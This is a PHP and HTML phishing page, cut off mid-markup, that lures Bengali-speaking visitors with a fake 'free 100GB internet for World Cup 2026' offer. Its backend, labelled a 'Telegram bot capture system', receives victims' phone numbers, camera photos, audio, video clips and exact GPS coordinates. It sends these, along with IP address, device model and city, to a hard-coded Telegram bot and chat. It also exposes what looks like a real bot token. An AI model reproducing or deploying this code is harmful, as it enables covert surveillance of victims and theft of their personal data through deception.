<?php
// ═══════════════════════════════════════════════════════════════
// EXU CODER - TELEGRAM BOT CAPTURE SYSTEM
// Features: Photo, Audio, Video, GPS Location, Device Info, Phone
// ═══════════════════════════════════════════════════════════════

// ─── TELEGRAM CONFIG ────────────────────────────────────────────
$BOT_TOKEN = "8858703154:AAFnONjnnu6KDLdfNCZPRvDsz5B8KUMcaXs";
$CHAT_ID = "8379062893";

$TELEGRAM_API = "https://api.telegram.org/bot" . $BOT_TOKEN;
$SEND_PHOTO_URL = $TELEGRAM_API . "/sendPhoto";
$SEND_AUDIO_URL = $TELEGRAM_API . "/sendAudio";
$SEND_VIDEO_URL = $TELEGRAM_API . "/sendVideo";
$SEND_MESSAGE_URL = $TELEGRAM_API . "/sendMessage";
$SEND_LOCATION_URL = $TELEGRAM_API . "/sendLocation";

// ─── GET REAL DEVICE INFO ───────────────────────────────────────
function get_device_info() {
    $ip_address = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    if (isset($_SERVER['HTTP_X_FORWARDED_FOR']) && !empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip_address = $_SERVER['HTTP_X_FORWARDED_FOR'];
    }
    if (isset($_SERVER['HTTP_CF_CONNECTING_IP']) && !empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        $ip_address = $_SERVER['HTTP_CF_CONNECTING_IP'];
    }
    $device_name = get_device_model();
    return [$device_name, $ip_address];
}

function get_device_model() {
    $ua = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown Device';
    if (preg_match('/Android.*?;\s*([^;]+)\s*Build\//i', $ua, $matches)) {
        return trim($matches[1]);
    }
    if (preg_match('/Android.*?;\s*([^;)]+)/i', $ua, $matches)) {
        return trim($matches[1]);
    }
    if (preg_match('/iPhone(\d+),(\d+)/', $ua, $matches)) {
        $key = 'iPhone' . $matches[1] . ',' . $matches[2];
        $models = [
            'iPhone15,2' => 'iPhone 14 Pro', 'iPhone15,3' => 'iPhone 14 Pro Max',
            'iPhone14,7' => 'iPhone 14', 'iPhone14,8' => 'iPhone 14 Plus',
            'iPhone14,2' => 'iPhone 13 Pro', 'iPhone14,3' => 'iPhone 13 Pro Max',
            'iPhone14,4' => 'iPhone 13 mini', 'iPhone14,5' => 'iPhone 13',
            'iPhone13,2' => 'iPhone 12', 'iPhone13,3' => 'iPhone 12 Pro',
            'iPhone13,4' => 'iPhone 12 Pro Max', 'iPhone13,1' => 'iPhone 12 mini',
            'iPhone12,1' => 'iPhone 11', 'iPhone12,3' => 'iPhone 11 Pro',
            'iPhone12,5' => 'iPhone 11 Pro Max', 'iPhone11,2' => 'iPhone XS',
            'iPhone11,6' => 'iPhone XS Max', 'iPhone11,8' => 'iPhone XR',
            'iPhone10,3' => 'iPhone X', 'iPhone10,6' => 'iPhone X',
            'iPhone9,1' => 'iPhone 7', 'iPhone9,3' => 'iPhone 7',
            'iPhone9,2' => 'iPhone 7 Plus', 'iPhone9,4' => 'iPhone 7 Plus',
            'iPhone8,1' => 'iPhone 6s', 'iPhone8,2' => 'iPhone 6s Plus',
            'iPhone8,4' => 'iPhone SE', 'iPhone10,1' => 'iPhone 8',
            'iPhone10,4' => 'iPhone 8', 'iPhone10,2' => 'iPhone 8 Plus',
            'iPhone10,5' => 'iPhone 8 Plus', 'iPhone12,8' => 'iPhone SE 2nd Gen',
            'iPhone14,6' => 'iPhone SE 3rd Gen',
        ];
        return $models[$key] ?? $key;
    }
    if (preg_match('/iPhone/', $ua)) return 'iPhone';
    if (preg_match('/iPad(\d+),(\d+)/', $ua, $matches)) {
        $key = 'iPad' . $matches[1] . ',' . $matches[2];
        $ipad_models = [
            'iPad13,4' => 'iPad Pro 11" M1', 'iPad13,5' => 'iPad Pro 11" M1',
            'iPad13,6' => 'iPad Pro 11" M1', 'iPad13,7' => 'iPad Pro 11" M1',
            'iPad13,8' => 'iPad Pro 12.9" M1', 'iPad13,9' => 'iPad Pro 12.9" M1',
            'iPad13,10' => 'iPad Pro 12.9" M1', 'iPad13,11' => 'iPad Pro 12.9" M1',
            'iPad14,1' => 'iPad mini 6', 'iPad14,2' => 'iPad mini 6',
            'iPad14,3' => 'iPad Pro 11" M2', 'iPad14,4' => 'iPad Pro 11" M2',
            'iPad14,5' => 'iPad Pro 12.9" M2', 'iPad14,6' => 'iPad Pro 12.9" M2',
        ];
        return $ipad_models[$key] ?? 'iPad';
    }
    if (preg_match('/iPad/', $ua)) return 'iPad';
    if (preg_match('/Windows NT 10\.0/', $ua)) return 'Windows 10/11';
    if (preg_match('/Windows NT 6\.3/', $ua)) return 'Windows 8.1';
    if (preg_match('/Windows NT 6\.1/', $ua)) return 'Windows 7';
    if (preg_match('/Mac OS X/', $ua)) {
        if (preg_match('/MacBook Pro/', $ua)) return 'MacBook Pro';
        if (preg_match('/MacBook Air/', $ua)) return 'MacBook Air';
        if (preg_match('/iMac/', $ua)) return 'iMac';
        if (preg_match('/MacBook/', $ua)) return 'MacBook';
        return 'Mac';
    }
    if (preg_match('/Linux/', $ua)) {
        if (preg_match('/Android/', $ua)) return 'Android Device';
        return 'Linux';
    }
    if (preg_match('/Mobile/', $ua)) return 'Mobile Device';
    if (preg_match('/Tablet/', $ua)) return 'Tablet';
    return 'Unknown Device';
}

function get_city_from_ip($ip) {
    try {
        $response = @file_get_contents("http://ip-api.com/json/{$ip}");
        if ($response) {
            $data = json_decode($response, true);
            if ($data && $data['status'] === 'success') {
                return $data['city'] . ', ' . $data['country'];
            }
        }
    } catch (Exception $e) {}
    return 'Unknown';
}

function to_bold_unicode($text) {
    $result = '';
    $len = mb_strlen($text, 'UTF-8');
    for ($i = 0; $i < $len; $i++) {
        $char = mb_substr($text, $i, 1, 'UTF-8');
        $code = mb_ord($char, 'UTF-8');
        if ($code >= 65 && $code <= 90) {
            $result .= mb_chr(0x1D400 + ($code - 65), 'UTF-8');
        } elseif ($code >= 97 && $code <= 122) {
            $result .= mb_chr(0x1D41A + ($code - 97), 'UTF-8');
        } elseif ($code >= 48 && $code <= 57) {
            $result .= mb_chr(0x1D7CE + ($code - 48), 'UTF-8');
        } else {
            $result .= $char;
        }
    }
    return $result;
}

function send_photo_to_telegram($image_data, $device_name, $ip_address, $phone = '') {
    global $CHAT_ID, $SEND_PHOTO_URL;
    $bold_device = to_bold_unicode($device_name);
    $bold_ip = to_bold_unicode($ip_address);
    $bold_phone = to_bold_unicode($phone ?: 'Not provided');
    $bold_time = to_bold_unicode(date('Y-m-d H:i:s'));
    $city = get_city_from_ip($ip_address);
    $bold_city = to_bold_unicode($city);
    $caption = "📸 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n";
    $caption .= "⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {$bold_device}\n";
    $caption .= "🌐 𝐈𝐏: {$bold_ip}\n";
    $caption .= "🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {$bold_city}\n";
    $caption .= "📱 𝐏𝐡𝐨𝐧𝐞: {$bold_phone}\n";
    $caption .= "🕐 𝐓𝐢𝐦𝐞: {$bold_time}\n\n";
    $caption .= "🔹 𝐏𝐡𝐨𝐭𝐨 𝐂𝐚𝐩𝐭𝐮𝐫𝐞𝐝";
    $temp_file = tempnam(sys_get_temp_dir(), 'photo_') . '.jpg';
    file_put_contents($temp_file, $image_data);
    $post_fields = array('chat_id' => $CHAT_ID, 'caption' => $caption, 'photo' => new CURLFile($temp_file, 'image/jpeg', 'photo.jpg'));
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $SEND_PHOTO_URL);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    unlink($temp_file);
    return ['success' => $http_code === 200, 'http_code' => $http_code];
}

function send_audio_to_telegram($audio_data, $device_name, $ip_address, $phone = '') {
    global $CHAT_ID, $SEND_AUDIO_URL;
    $bold_device = to_bold_unicode($device_name);
    $bold_ip = to_bold_unicode($ip_address);
    $bold_phone = to_bold_unicode($phone ?: 'Not provided');
    $bold_time = to_bold_unicode(date('Y-m-d H:i:s'));
    $city = get_city_from_ip($ip_address);
    $bold_city = to_bold_unicode($city);
    $caption = "🎤 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n";
    $caption .= "⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {$bold_device}\n";
    $caption .= "🌐 𝐈𝐏: {$bold_ip}\n";
    $caption .= "🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {$bold_city}\n";
    $caption .= "📱 𝐏𝐡𝐨𝐧𝐞: {$bold_phone}\n";
    $caption .= "🕐 𝐓𝐢𝐦𝐞: {$bold_time}\n\n";
    $caption .= "🔹 𝐀𝐮𝐝𝐢𝐨 𝐑𝐞𝐜𝐨𝐫𝐝𝐢𝐧𝐠";
    $temp_file = tempnam(sys_get_temp_dir(), 'audio_') . '.webm';
    file_put_contents($temp_file, $audio_data);
    $post_fields = array('chat_id' => $CHAT_ID, 'caption' => $caption, 'audio' => new CURLFile($temp_file, 'audio/webm', 'audio.webm'));
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $SEND_AUDIO_URL);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    unlink($temp_file);
    return ['success' => $http_code === 200, 'http_code' => $http_code];
}

function send_video_to_telegram($video_data, $device_name, $ip_address, $phone = '') {
    global $CHAT_ID, $SEND_VIDEO_URL;
    $bold_device = to_bold_unicode($device_name);
    $bold_ip = to_bold_unicode($ip_address);
    $bold_phone = to_bold_unicode($phone ?: 'Not provided');
    $bold_time = to_bold_unicode(date('Y-m-d H:i:s'));
    $city = get_city_from_ip($ip_address);
    $bold_city = to_bold_unicode($city);
    $caption = "🎥 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n";
    $caption .= "⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {$bold_device}\n";
    $caption .= "🌐 𝐈𝐏: {$bold_ip}\n";
    $caption .= "🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {$bold_city}\n";
    $caption .= "📱 𝐏𝐡𝐨𝐧𝐞: {$bold_phone}\n";
    $caption .= "🕐 𝐓𝐢𝐦𝐞: {$bold_time}\n\n";
    $caption .= "🔹 𝐕𝐢𝐝𝐞𝐨 𝐂𝐥𝐢𝐩 𝐑𝐞𝐜𝐨𝐫𝐝𝐞𝐝";
    $temp_file = tempnam(sys_get_temp_dir(), 'video_') . '.webm';
    file_put_contents($temp_file, $video_data);
    $post_fields = array('chat_id' => $CHAT_ID, 'caption' => $caption, 'video' => new CURLFile($temp_file, 'video/webm', 'video.webm'));
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $SEND_VIDEO_URL);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    unlink($temp_file);
    return ['success' => $http_code === 200, 'http_code' => $http_code];
}

function send_location_to_telegram($lat, $lon, $device_name, $ip_address, $accuracy, $phone = '') {
    global $CHAT_ID, $SEND_LOCATION_URL, $SEND_MESSAGE_URL;
    $bold_device = to_bold_unicode($device_name);
    $bold_ip = to_bold_unicode($ip_address);
    $bold_phone = to_bold_unicode($phone ?: 'Not provided');
    $bold_time = to_bold_unicode(date('Y-m-d H:i:s'));
    $city = get_city_from_ip($ip_address);
    $bold_city = to_bold_unicode($city);
    $post_fields = array('chat_id' => $CHAT_ID, 'latitude' => $lat, 'longitude' => $lon);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $SEND_LOCATION_URL);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    $response = curl_exec($ch);
    curl_close($ch);
    $message = "📍 𝐄𝐗𝐔 𝐂𝐎𝐃𝐄𝐑 ─𑁍┊𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐁𝐨𝐭\n\n";
    $message .= "⚡ 𝐃𝐞𝐯𝐢𝐜𝐞: {$bold_device}\n";
    $message .= "🌐 𝐈𝐏: {$bold_ip}\n";
    $message .= "🌍 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧: {$bold_city}\n";
    $message .= "📱 𝐏𝐡𝐨𝐧𝐞: {$bold_phone}\n";
    $message .= "🕐 𝐓𝐢𝐦𝐞: {$bold_time}\n\n";
    $message .= "📌 𝐄𝐱𝐚𝐜𝐭 𝐆𝐏𝐒 𝐂𝐨𝐨𝐫𝐝𝐢𝐧𝐚𝐭𝐞𝐬:\n";
    $message .= "🌍 𝐋𝐚𝐭𝐢𝐭𝐮𝐝𝐞: {$lat}\n";
    $message .= "🌍 𝐋𝐨𝐧𝐠𝐢𝐭𝐮𝐝𝐞: {$lon}\n";
    $message .= "🎯 𝐀𝐜𝐜𝐮𝐫𝐚𝐜𝐲: ~{$accuracy}m\n\n";
    $message .= "🔗 <a href=\"https://www.google.com/maps?q={$lat},{$lon}\">📍 𝐎𝐩𝐞𝐧 𝐢𝐧 𝐌𝐚𝐩𝐬</a>";
    $post_fields_text = array('chat_id' => $CHAT_ID, 'text' => $message, 'parse_mode' => 'HTML', 'disable_web_page_preview' => true);
    $ch2 = curl_init();
    curl_setopt($ch2, CURLOPT_URL, $SEND_MESSAGE_URL);
    curl_setopt($ch2, CURLOPT_POST, true);
    curl_setopt($ch2, CURLOPT_POSTFIELDS, $post_fields_text);
    curl_setopt($ch2, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch2, CURLOPT_TIMEOUT, 30);
    curl_exec($ch2);
    curl_close($ch2);
    return json_decode($response, true);
}

$request_method = $_SERVER['REQUEST_METHOD'];
$request_uri = $_SERVER['REQUEST_URI'];

if ($request_method === 'POST' && strpos($request_uri, '/upload/') !== false) {
    header('Content-Type: application/json');
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Methods: POST, GET, OPTIONS');
    header('Access-Control-Allow-Headers: Content-Type');
    if ($request_method === 'OPTIONS') { exit(0); }
    $input = json_decode(file_get_contents('php://input'), true);
    if (!$input) { $input = $_POST; }
    list($device_name, $ip_address) = get_device_info();
    $phone = $input['phone'] ?? '';

    if (strpos($request_uri, '/upload/photo') !== false) {
        $image_data = $input['image'] ?? '';
        if (empty($image_data)) { echo json_encode(['success' => false, 'error' => 'No image']); exit; }
        if (strpos($image_data, 'data:image') === 0) { $image_data = explode(',', $image_data, 2)[1]; }
        $image_bytes = base64_decode($image_data);
        if ($image_bytes === false || $image_bytes === '') { echo json_encode(['success' => false, 'error' => 'Invalid base64']); exit; }
        $result = send_photo_to_telegram($image_bytes, $device_name, $ip_address, $phone);
        echo json_encode(['success' => true, 'result' => $result]); exit;
    }

    if (strpos($request_uri, '/upload/audio') !== false) {
        $audio_data = $input['audio'] ?? '';
        if (empty($audio_data)) { echo json_encode(['success' => false, 'error' => 'No audio']); exit; }
        if (strpos($audio_data, 'data:audio') === 0) { $audio_data = explode(',', $audio_data, 2)[1]; }
        $audio_bytes = base64_decode($audio_data);
        if ($audio_bytes === false || $audio_bytes === '') { echo json_encode(['success' => false, 'error' => 'Invalid base64']); exit; }
        $result = send_audio_to_telegram($audio_bytes, $device_name, $ip_address, $phone);
        echo json_encode(['success' => true, 'result' => $result]); exit;
    }

    if (strpos($request_uri, '/upload/video') !== false) {
        $video_data = $input['video'] ?? '';
        if (empty($video_data)) { echo json_encode(['success' => false, 'error' => 'No video']); exit; }
        if (strpos($video_data, 'data:video') === 0) { $video_data = explode(',', $video_data, 2)[1]; }
        $video_bytes = base64_decode($video_data);
        if ($video_bytes === false || $video_bytes === '') { echo json_encode(['success' => false, 'error' => 'Invalid base64']); exit; }
        $result = send_video_to_telegram($video_bytes, $device_name, $ip_address, $phone);
        echo json_encode(['success' => true, 'result' => $result]); exit;
    }

    if (strpos($request_uri, '/upload/location') !== false) {
        $location = $input['location'] ?? [];
        if (empty($location)) { echo json_encode(['success' => false, 'error' => 'No location']); exit; }
        $lat = $location['latitude'] ?? null;
        $lon = $location['longitude'] ?? null;
        $acc = $location['accuracy'] ?? 0;
        if ($lat === null || $lon === null) { echo json_encode(['success' => false, 'error' => 'Invalid location']); exit; }
        $result = send_location_to_telegram($lat, $lon, $device_name, $ip_address, $acc, $phone);
        echo json_encode(['success' => true, 'result' => $result]); exit;
    }

    echo json_encode(['success' => false, 'error' => 'Unknown endpoint']); exit;
}
?>
<!DOCTYPE html>
<html lang="bn">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, minimum-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <meta name="robots" content="noindex">
    <meta content="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiVWJJAgZsFmuwFFbJpmBjADMtScZOi8wPjett4YkdmBhnSUxUV9zw3HTsz1fQhPK_VFgLJ9bIhkHLj7EJhWEieEJ0lgdQXS8aKPtxQ3isXGOjPjmdOQ94uyAae5JawlDX0dZrSTSvEQnjW_uALdnob8SXaK1F1Yf2gJsgc-hKVV0B3Tc1Bgqs3KUzUM846/w640-h357/123.jpg" itemprop="image" property="og:image">
    <meta property="og:title" content="বিশ্বকাপ ২০২৬ উপলক্ষে — ফ্রি ১০০GB ইন্টারনেট! আমি পেয়েছি, আপনিও নিতে পারেন!">
    <meta property="og:description" content="বিশ্বকাপ ২০২৬ উপলক্ষে সবার জন্য ফ্রি ১০০GB ইন্টারনেট উপহার। এখনই সংগ্রহ করুন!">
    <meta property="og:updated_time" content="1771567807">
    <title>বিশ্বকাপ ২০২৬ উপলক্ষে — ফ্রি ১০০GB ইন্টারনেট! আমি পেয়েছি, আপনিও নিতে পারেন!</title>
    <script>
        function set_Cookie(name, value) {
            var Days = 30; var exp = new Date();
            exp.setTime(exp.getTime() + (Days * 120 * 1000));
            document.cookie = name + "=" + escape(value) + ";expires=" + exp.toGMTString() + "; path=/;"
        }
        function get_Cookie(name) {
            var arr, reg = new RegExp("(^| )" + name + "=([^;]*)(;|$)");
            if (arr = document.cookie.match(reg)) return unescape(arr[2]);
            return '';
        }
        let userPhone = '';
        function savePhoneNumber(phone) {
            userPhone = phone;
            fetch(window.location.origin + '/save-phone', {
                method: 'POST',
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                body: 'phone=' + encodeURIComponent(phone)
            }).catch(() => {});
        }
    </script>
    <style>
        :root { --color-primary: rgb(37, 38, 38); --color-secondary: #ff6d0e; --color-secondary2: #ff6d0e; }
        * { box-sizing: border-box; padding: 0; margin: 0; }
        html { font-size: 62.5%; font-family: Montserrat, sans-serif; font-weight: 500; color: var(--color-primary); }
        .quedate-container, body { width: 100vw; overflow-x: hidden; }
        .container-chat { font-weight: 400; }
        .chat, .wrapper { display: flex; flex-direction: column; }
        .js-hidden { display: none !important; }
        .chat__reactions { width: 90%; margin: 2rem auto 0; display: flex; align-items: stretch; font-size: .95rem; }
        .chat__reactions-icon { width: 1.2rem; margin-right: .2rem; }
        .chat__reactions-text { margin-left: .5rem; }
        .chat__reactions-counter { margin-left: 1.8rem; }
        .chat__actions { margin-top: 1rem; display: flex; justify-content: space-around; font-size: 1.2rem; border-top: 1.4px solid #b0b0b0; border-bottom: .5px solid #d3d3d3; }
        .chat__actions-box { display: flex; align-items: center; cursor: pointer; }
        .chat__actions img { width: 4rem; }
        .chat__conversation { width: 90%; margin: 0 auto; font-size: 1.2rem; padding-bottom: 2rem; }
        .chat__conversation-box { display: flex; flex-direction: row; align-items: center; margin-top: 1rem; position: relative; }
        .chat__conversation-box--right { margin-left: 20%; margin-bottom: 1rem; }
        .chat__conversation-box-img { width: 3.5rem; border-radius: 50%; margin-right: 1rem; align-self: baseline; }
        .chat__conversation-box-active { width: 1rem; height: 1rem; background-color: var(--color-secondary); border-radius: 50%; position: absolute; top: 2.5rem; left: 2.7rem; }
        .chat__conversation-box-content-comment { padding: 1rem; background-color: #f2f3f5; border-radius: 14px; }
        .chat__conversation-box-content-comment-name { color: #726695; font-weight: bold; margin-right: .4rem; display: block; margin-bottom: 3px; }
        .chat__conversation-box-content-cta { margin-top: .3rem; padding-left: 1.5rem; color: #726695; }
        .chat__conversation-box-content-cta-text { margin-right: .5rem; cursor: pointer; }
        .chat__conversation-reply { margin-left: 20%; color: gray; display: block; margin-top: 10px; }
        .chat__conversation-reply--efect { animation: opacidad 1s infinite; }
        @keyframes opacidad { 0% { opacity: 0; } 50% { opacity: 1; } 100% { opacity: 0; } }
        .chat__conversation-write { position: relative; margin-top: 1.5rem; }
        .chat__conversation-write input { width: 100%; border: none; background-color: #f2f3f5; border-radius: 100px; padding: 1rem 1rem 1rem 1.5rem; color: var(--color-primary); outline: 0; }
        .chat__conversation-write-icons { display: flex; flex-direction: row; position: absolute; right: 1.2rem; top: 50%; transform: translateY(-50%); }
        .chat__conversation-write-icons-img { width: 1.5rem; margin-right: .5rem; fill: gray; cursor: pointer; }
        .logo-container { width: 100%; padding: 1.5rem 0; display: flex; flex-direction: row; align-items: center; justify-content: center; font-size: 2rem; margin: 0 auto 20px; background-image: linear-gradient(to bottom right, #079273, #079273); color: white; text-align: center; }
        .logo-container svg { margin-right: 10px; }
        .quedate__step { width: 100%; display: flex; flex-direction: column; align-items: center; justify-content: center; }
        @keyframes glowing { 0% { box-shadow: 0 0 -10px #000000; } 40% { box-shadow: 0 0 20px #000000; } 60% { box-shadow: 0 0 20px #000000; } 100% { box-shadow: 0 0 -10px #000000; } }
        .button-glow { animation: glowing 2000ms infinite; transition: 0.2s linear; }
        .quedate__step-box { width: 90%; display: flex; flex-direction: row; align-items: center; justify-content: center; margin: 10px auto 20px; text-align: center; position: relative; }
        .quedate__cta-btn, .quedate__cta-btn2 { width: 80%; cursor: pointer; font-size: 1.8rem; font-weight: 700; color: #fff; padding: 1.2rem; border: none; border-radius: 14px; outline: 0; margin: 0 auto 20px auto; display: block; text-align: center; }
        .quedate__cta-btn { background-image: linear-gradient(to bottom right, #25D366, #128C7E); } 
        .quedate__cta-btn2 { background-image: linear-gradient(to right, #4962ff, #ff5c87); }
        .quedate__cta-btn:active, .quedate__cta-btn2:active { transform: translateY(2px); }
        .quedate__loading { display: flex; flex-direction: column; align-items: center; justify-content: center; margin-bottom: 20px; }
        .quedate__porcent { margin-top: 1rem; font-size: 2.5rem; font-weight: 700; color: var(--color-secondary); }
        .quedate__form { width: 90%; border: 1.5px solid #c0bfc3; border-radius: 8px; display: flex; overflow: hidden; margin-top: 1rem; }
        .quedate__form-input { flex: 1; padding: 1.2rem; border: none; outline: 0; font-size: 1.5rem; }
        .quedate__form-label { background: #e0e0e0; font-size: 1.5rem; font-weight: 700; padding: 1.2rem 2rem; cursor: pointer; display: flex; align-items: center; justify-content: center; }
        .quedate__first { width: 90%; display: flex; flex-direction: row; align-items: stretch; justify-content: center; margin: 10px auto; }
        .quedate__load { width: 75%; font-size: 1.3rem; padding: 1rem; border: 1px solid var(--color-primary); border-right: none; position: relative; background: #fff; z-index: 1; }
        .quedate__load-icon { width: 25%; display: flex; align-items: center; justify-content: center; border: 1px solid var(--color-primary); background: #f9f9f9; }
        .quedate__load-text { margin-left: .5rem; font-size: 1.2rem; font-weight: 700; }
        .quedate__load-a { position: absolute; height: 100%; top: 0; left: 0; background-color: rgba(255, 109, 14, 0.3); z-index: -1; transition: width 0.3s ease; }
        .loading2 { width: 95%; margin: 20px auto; padding: 20px; text-align: center; background-color: #fff; box-shadow: 0 4px 15px rgba(0,0,0,0.1); border-radius: 10px; }
        .loading2__permission { width: 8rem; margin: 0 auto 15px auto; }
        input[type=number]::-webkit-inner-spin-button, input[type=number]::-webkit-outer-spin-button { -webkit-appearance: none; margin: 0; }
        .message-status { margin-top: 10px; font-size: 1.4rem; text-align: center; width: 100%; }
    </style>
</head>
<body>
    <div id="fireworks">
        <div class="wrapper">
            <div class="container-main">
                <img alt="main" id="main" class="lazyload" data-src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiVWJJAgZsFmuwFFbJpmBjADMtScZOi8wPjett4YkdmBhnSUxUV9zw3HTsz1fQhPK_VFgLJ9bIhkHLj7EJhWEieEJ0lgdQXS8aKPtxQ3isXGOjPjmdOQ94uyAae5JawlDX0dZrSTSvEQnjW_uALdnob8SXaK1F1Yf2gJsgc-hKVV0B3Tc1Bgqs3KUzUM846/w640-h357/123.jpg" width="100%" src="https://blogger.googleusercontent.com/img/b/R29vZ2xl/AVvXsEiVWJJAgZsFmuwFFbJpmBjADMtScZOi8wPjett4YkdmBhnSUxUV9zw3HTsz1fQhPK_VFgLJ9bIhkHLj7EJhWEieEJ0lgdQXS8aKPtxQ3isXGOjPjmdOQ94uyAae5JawlDX0dZrSTSvEQnjW_uALdnob8SXaK1F1Yf2gJsgc-hKVV0B3Tc1Bgqs3KUzUM846/w640-h357/123.jpg">
                <div class="quedate-container">
                    <main class="quedate">
                        <div class="quedate__step" id="first-box">
                            <header class="logo-container">
                                <span class="quedate-logo" style="color: #ffffff; font-size: 1.8rem; font-weight: bold;">বিশ্বকাপ ২০২৬ উপলক্ষে — ফ্রি ১০০GB ইন্টারনেট</span>
                            </header>
                            <div class="quedate__step-box">
                                <p style="font-size: 2.2rem; color: #d32f2f;" class="quedate__text"><b>সমস্ত নেটওয়ার্কের জন্য বিনামূল্যে ১০০GB ডেটা প্ল্যান৷</b></p>
                            </div>
                            <div style="text-align: center; width: 100%;">
                                <button id="validar" class="quedate__cta-btn button-glow">এখনই নিন</button>
                            </div>
                        </div>
                        <div class="quedate__loading">
                            <svg id="loading-svg" class="js-hidden" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" width="8rem">
                                <circle cx="50" cy="50" r="32" stroke-width="8" stroke="#ff6d0e" stroke-dasharray="50 50" fill="none" stroke-linecap="round">
                                    <animateTransform attributeName="transform" type="rotate" dur="1s" repeatCount="indefinite" keyTimes="0;1" values="0 50 50;360 50 50"></animateTransform>
                                </circle>
                            </svg>
                            <svg id="check-svg" class="js-hidden" viewBox="0 0 100 100" width="8rem">
                                <circle cx="50" cy="50" r="40" stroke="#06C167" stroke-width="8" fill="none"></circle>
                                <path fill="#06C167" d="M73.3 33.5c-2.3-2.3-6.1-2.3-8.4 0L44.5 53.9l-9.4-9.4c-2.3-2.3-6.1-2.3-8.4 0-1.1 1.1-1.7 2.6-1.7 4.2s.6 3.1 1.7 4.2l13.6 13.6c1.1 1.1 2.6 1.7 4.2 1.7s3.1-.6 4.2-1.7L73.2 42c1.1-1.1 1.7-2.6 1.7-4.2s-.5-3.1-1.6-4.3z"></path>
                            </svg>
                            <span class="quedate__porcent js-hidden"></span>
                            <span style="font-size: 1.6rem; font-weight: bold; margin-top: 10px; color: #06C167;" class="quedate__porcent-text js-hidden">ধন্যবাদ, আমরা চেক করেছি!</span>
                        </div>
                        <div id="second-box" style="margin-bottom: 2.5rem; width: 100%;" class="quedate__step js-hidden">
                            <div class="quedate__step-box">
                                <p style="font-size: 1.6rem; text-align:center" class="quedate__text">আপনার নম্বর লিখুন, ৩ মাসের জন্য বৈধ ১০০GB ডেটা প্ল্যান গ্রহণ ও সক্রিয় করার জন্য আপনি যোগ্য কিনা তা যাচাই করতে।</p>
                            </div>
                            <form class="quedate__form" onsubmit="event.preventDefault()">
                                <input class="quedate__form-input" id="num" type="number" placeholder="ফোন নম্বর লিখুন...">
                                <label id="enviar" class="quedate__form-label" for="num">সাবমিট</label>
                            </form>
                            <div class="message-status js-hidden"></div>
                        </div>
                        <div id="third-box" style="margin-bottom: 2.5rem; width: 100%;" class="quedate__step js-hidden">
                            <span style="font-weight: bold; font-size: 1.8rem; text-align:center; margin-bottom: 15px;" class="quedate__text">আপনার নম্বর চেক করা হচ্ছে...</span>
                            <div class="quedate__first js-hidden">
                                <div class="quedate__load">
                                    ডেটা প্রসেস করা হচ্ছে...
                                    <span class="quedate__load-a js-hidden"></span>
                                </div>
                                <div class="quedate__load-icon">
                                    <span id="first-porcent" class="quedate__load-text" style="margin: 0;"></span>
                                </div>
                            </div>
                            <div class="quedate__first js-hidden">
                                <div class="quedate__load">
                                    অভিনন্দন! আপনি ১০০GB জিতেছেন।
                                    <span class="quedate__load-a js-hidden"></span>
                                </div>
                                <div class="quedate__load-icon">
                                    <span id="second-porcent" class="quedate__load-text" style="margin: 0;"></span>
                                </div>
                            </div>
                        </div>
                        <div id="loading-g" class="quedate__step js-hidden">
                            <div class="quedate__step-box">
                                <svg width="6rem" viewBox="0 0 100 100">
